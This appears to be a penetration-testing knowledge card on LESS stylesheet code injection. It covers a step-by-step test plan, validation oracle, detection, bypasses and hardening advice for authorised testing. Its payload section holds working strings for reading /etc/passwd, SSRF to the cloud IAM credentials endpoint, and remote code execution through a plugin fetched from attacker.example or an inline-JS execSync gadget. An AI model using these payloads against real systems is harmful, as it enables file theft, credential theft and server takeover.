# LESS Code Injection (LFR, SSRF & RCE)

`pentesting-web/xs-search/css-injection/less-code-injection.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/xs-search/css-injection/less-code-injection.md)

> When user input is concatenated into a string parsed by a LESS compiler, injected @import (inline) directives read local files, perform SSRF (incl. cloud metadata), and via @plugin or inline backtick JS escalate to server-side RCE.

## Fire when you see (fingerprints)
- Parameter directly embedded into a stylesheet string parsed by a LESS engine (e.g. ?param= reflected into CSS)
- LESS preprocessor in use (Less.js / Node, less.php)
- SugarCRM endpoint /rest/v10/css/preview?param= (SA-2024-059 / CVE-2024-58258)
- Verbose app errors exposing parse failures with fields like extract (offending + adjacent lines)


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* confirm a request param/path segment lands in a stylesheet string parsed by a LESS engine (or a SugarCRM `/rest/v10/css/preview?param=` endpoint, or a verbose LESS parse error exposing an `extract` field) · *expect:* the injected value appears — possibly transformed — in a `text/css` response, OR a LESS parser error fires · *→* pass: P1 · fail: class not present here, stop.
- [P0.2] controlled account/session if the endpoint is authed; proxy on; capture clean baseline of the CSS-producing request.

**P1 · Surface mapping**
- [P1.1] enumerate every endpoint returning `text/css` where a param/path segment is reflected into the stylesheet (theme/color/branding/preview/customizer params); flag SugarCRM `/rest/v10/css/preview?baseUrl=1&param=` (CVE-2024-58258) if that stack is present. One line per surface.
- [P1.2] fingerprint the engine — Less.js (Node) vs less.php — from error strings / stack traces / headers; this decides whether `@plugin`-RCE is in play or only file-read + SSRF.

**P2 · Detection probes**
- [P2.1] *do:* inject `;` then `}` to terminate the declaration and close the block · *expect:* parse-error delta or changed CSS structure vs baseline = injection reaches the parser · *→* pass: P2.2 · fail: input sanitized, stop.
- [P2.2] *do:* `@import (inline) 'http://<oob>/less-canary';` · *expect:* DNS/HTTP hit on your OOB listener = import resolves server-side (SSRF live) · *→* pass: P3 · fail: try plain non-`(inline)` `@import`, then P2.3.
- [P2.3] *do:* plain `@import "../../../../../../etc/sysctl.conf";` · *expect:* app error echoes offending + adjacent lines in an `extract` field = file content leaks via parser diagnostics even when `(inline)` is filtered · *→* pass: P3 · fail: no verbose error, next angle.

**P3 · Confirmation**
- [P3.1] *do:* send the bracketed data:-marker payload (see Payloads — `@@START@@`/`@@END@@` framing `/etc/passwd`); compare against a markers-only request with no inner import · *expect:* markers-only returns an empty frame, import returns `/etc/passwd` bytes framed between them — that one-changed-variable delta = local file read confirmed · *→* pass: P4.

**P4 · Exploitation ladder**
- [P4.1] *do:* read ONE benign readable file (app config path or `/etc/passwd`) via the marker payload · *expect:* file bytes in CSS = LFR demonstrated · floor: one proof file, no bulk exfil · *→* P4.2.
- [P4.2] *do:* `@import (inline) "http://127.0.0.1:<port>/"` and internal hostnames · *expect:* internal-only response body carved into CSS = SSRF to internal reachable · floor: loopback/private first · *→* P4.3.
- [P4.3] *do:* cloud-metadata import (see Payloads — `169.254.169.254/.../iam/security-credentials/`) · *expect:* IAM role name returned · floor: ONLY if target is cloud AND scope explicitly permits metadata; STOP at the role-name proof — do not pull live credential material · *→* P4.4.
- [P4.4] *do:* `@plugin "https://<oob>/less-plugin.js"` serving a plugin whose `install()` does an OOB DNS/HTTP callback (NOT the `execSync` in Payloads) · *expect:* OOB hit = server-side JS execution · floor: benign callback only, operator-fires, no destructive command · *→* P4.5.
- [P4.5] *do:* legacy inline-JS backtick probe (see Payloads) only if Less<3.0.0 / `javascriptEnabled:true` · *expect:* `id` output in compiled CSS = inline-JS RCE · note: failure proves only inline JS disabled, not that `@plugin` or dangerous `@import` are disabled.

**P5 · Escalation & chaining**
- [P5.1] LFR → read one app config/secret file → pivot to auth bypass / wider disclosure (ref Related: *LFI / local file read*); pivot condition = a readable secrets path.
- [P5.2] SSRF → cloud metadata/IAM temp creds → org pivot (ref Related: *SSRF (cloud metadata/IAM)*); pivot condition = metadata reachable AND creds usable within scope.
- [P5.3] `@plugin` / inline-JS → full server-side RCE ceiling; pivot condition = plugin rule enabled or `javascriptEnabled:true`.

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture baseline CSS vs injected CSS, the exact changed param, OOB listener logs (SSRF/plugin), marker-framed file bytes, raw req/resp + HAR + screenshot; run the 8-gate; severity = the HIGHEST rung actually demonstrated on this target (LFR / SSRF / RCE), never the whole ladder when only LFR landed.

**P7 · Write-back**
- record confirmed / refuted / blocked-by-control + evidence ref to this card's `## Live results` and engagement memory; a `(inline)`-filtered-but-`extract`-leaks result or a plugins-disabled-but-`@import`-live result is a first-class partial, log it.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** per rung, specialised to the LESS compiler — LFR: a benign/known-harmless file returned VERBATIM framed between the `@@START@@`/`@@END@@` markers, with a markers-only request returning an EMPTY frame (the one-changed-variable delta); SSRF: a unique-token OOB DNS/HTTP callback from the target egress IP via `@import (inline) 'http://<oob>/…'` (blind still confirmed); RCE: a unique-token OOB callback fired by the `@plugin` `install()`/top-level, OR `id`→`uid=` carried into compiled CSS by the inline-JS backtick.
- **Success shapes:** LFR via `(inline)` absolute/traversal/`file://`, AND — when `(inline)` is filtered — file bytes leaking through the verbose parse-error `extract` field (a rejected plain `@import` is NOT a negative); SSRF reaching loopback/private/cloud-metadata (`169.254.169.254/…/iam/security-credentials/` → role name); RCE via `@plugin` (Node CommonJS require) OR legacy inline-JS (Less<3.0.0 / `javascriptEnabled:true`). A failed backtick probe proves ONLY inline-JS disabled — it does NOT rule out `@plugin` or dangerous `@import`.
- **Benign proof (floor):** one benign file, OR one OOB token (SSRF/plugin), OR the metadata ROLE NAME only — stop there; never pull live IAM credential material, use an OOB-callback plugin (never the `execSync` gadget), one proof per rung.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact) — score the HIGHEST rung actually demonstrated, never the whole ladder when only LFR landed. Anchor: `@plugin`/inline-JS RCE (OOB or `uid=`) = Critical; SSRF→cloud-metadata privileged response = Critical, internal-service reached = High, outbound-only callback = Medium; LFR of one benign file = Medium (High if it reaches a secret).
- **Fallback:** clean deterministic oracle (marker-framed bytes / OOB token / `uid=`); no judge needed.

**Dedup:** per-input · key = endpoint route-template + the injected param/path-segment that reaches the LESS string (each injection point = its own finding; `(inline)`-filtered-but-`extract`-leaks or plugins-disabled-but-`@import`-live is a first-class partial) (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Identify a param embedded inside a LESS-processed stylesheet string
- Inject ; to terminate the previous declaration and } to close the current block, then add directives
- Bracket imports with data: URI markers (@@START@@ / @@END@@) to carve fetched content out of compiled CSS output
- Start with an attacker callback URL to confirm import resolves server-side; then test loopback/private addresses and harmless readable files
- Record status, body, timing and structured error fields — blocked inline response may still be blind SSRF; rejected plain import may leak file content in parser diagnostics (extract)
- Backtick JS probe failing only proves inline JS disabled — does not rule out @plugin or dangerous imports


## Exploitation
- @import (inline) '<URL>' copies the imported resource into CSS output unprocessed → read local files (absolute path, traversal, or file:// if compiler accepts) and remote/internal resources (SSRF)
- Node.js Less: (inline) accepts normal absolute/relative filesystem paths (file:// not required); if inline is filtered, a plain @import still forces the compiler to parse the target as Less, leaking it via verbose parse errors
- SSRF to cloud metadata: @import (inline) "http://169.254.169.254/latest/meta-data/iam/security-credentials/"
- RCE via @plugin: @plugin "https://attacker/less-plugin.js" — Node plugin loader evaluates JS source via CommonJS require; remote file's top-level code and install() run during compilation
- Legacy inline JavaScript (Less < 3.0.0 or javascriptEnabled:true / lessc --js): backtick JS expression executes during compile


## Escalation
- Local file read / LFI → SSRF (internal + cloud metadata/IAM creds) → server-side JavaScript RCE via @plugin or inline backtick JS
- Safe authorized probe: make the plugin do an out-of-band DNS/HTTP callback instead of a destructive command


## Bypasses
- If (inline) option is filtered, a plain @import still parses the file and verbose errors disclose contents
- Test local vs HTTP(S) plugin/import locations separately — configured file managers decide which schemes are supported; disabling plugins does NOT disable @import


## Payloads
```
1; @import (inline) 'data:text/plain,@@START@@'; @import (inline) '/etc/passwd'; @import (inline) 'data:text/plain,@@END@@'; //
@import (inline) "../../../../../../etc/passwd";
@import "../../../../../../etc/sysctl.conf"; // inspect full parse error
1; @import (inline) "http://169.254.169.254/latest/meta-data/iam/security-credentials/";
@plugin "https://attacker.example/less-plugin.js"; with module.exports={install(){require("child_process").execSync("id > /tmp/less-rce")}}
@out: `global.process.getBuiltinModule("child_process").execSync("id").toString()`; .probe { result: "@{out}"; }
SugarCRM PoC: GET {TARGET}rest/v10/css/preview?baseUrl=1¶m=<urlencoded-LESS>
```


## Tools
- Less.js (Node) / lessc
- less.php
- curl + python3 urllib.parse.quote (PoC script)


## Notes
- Real-world case: SugarCRM (ranges in SA-2024-059) /rest/v10/css/preview?param= → unauthenticated SSRF + local file read (KIS-2025-04, CVE-2024-58258); do not reduce to a blanket ≤14.0.0 claim
- Hardening: javascriptEnabled:false, disablePluginRule:true (lessc --disable-plugin-rule), custom file manager resolving traversal/symlinks/redirects, deny private/link-local + non-needed schemes, sandbox compiler


## Related
- CSS injection / XS-Search
- SSRF (cloud metadata/IAM)
- LFI / local file read
- CSS preprocessor injection
